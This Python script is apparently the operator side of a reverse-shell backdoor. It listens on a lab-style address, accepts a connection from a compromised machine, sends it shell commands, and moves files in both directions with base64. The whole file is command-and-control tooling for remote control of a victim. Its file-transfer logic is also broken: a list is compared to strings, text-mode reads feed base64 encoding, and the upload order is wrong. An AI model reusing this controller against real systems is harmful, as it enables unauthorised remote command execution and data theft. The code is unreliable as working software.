import socket
import json
import base64

class MyServer:
    def __init__(self, ip, port):
        self.listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

        self.listener.bind((ip, port))
        self.listener.listen(1)

        print(f"[*] Listening on {ip}:{port}")

        self.connection, self.address = self.listener.accept()
        print(f"[*] Connected by {self.address}")

    def json_send(self, data):
        try:
            json_data = json.dumps(data)
            self.connection.send(json_data.encode("utf-8"))
        except Exception as e:
            print(f"[SEND ERROR]: {e}")

    def json_receive(self):
        try:
            raw = self.connection.recv(4096)

            if not raw:
                return None

            decoded = raw.decode("utf-8")
            return json.loads(decoded)

        except json.JSONDecodeError:
            print("[JSON ERROR] Geçersiz JSON geldi.")
            return None

        except Exception as e:
            print(f"[RECEIVE ERROR]: {e}")
            return None

    def command_execution(self,command):

        self.json_send(command)
        if command[0] == "quit":
            self.connection.close()
            exit()
        return self.json_receive()

    def save_file(self,path,content):
        with open(path, "wb") as file:
            file.write(base64.b64decode(content))
        return "successfully saved file"

    def read_file(self,path):
        with open(path) as file:
            return base64.b64encode(file.read())

    def start(self):
        try:
            while True:
               command_input= input(" Enter Command : ")
               command_input=command_input.split(" ")
               command_output = self.command_execution(command_input)

               if command_input=="download":
                   command_output = self.save_file(command_input[1],command_output)
               elif command_input=="upload":
                   my_content = self.read_file(command_input[1])
                   command_input.append(my_content)

               print(command_output)
        except Exception as e:
            print(f"[ERROR] {e}")
        finally:
            self.connection.close()
            self.listener.close()
            print("[*] Server stopped.")


server = MyServer("10.0.2.15", 8080)
server.start()
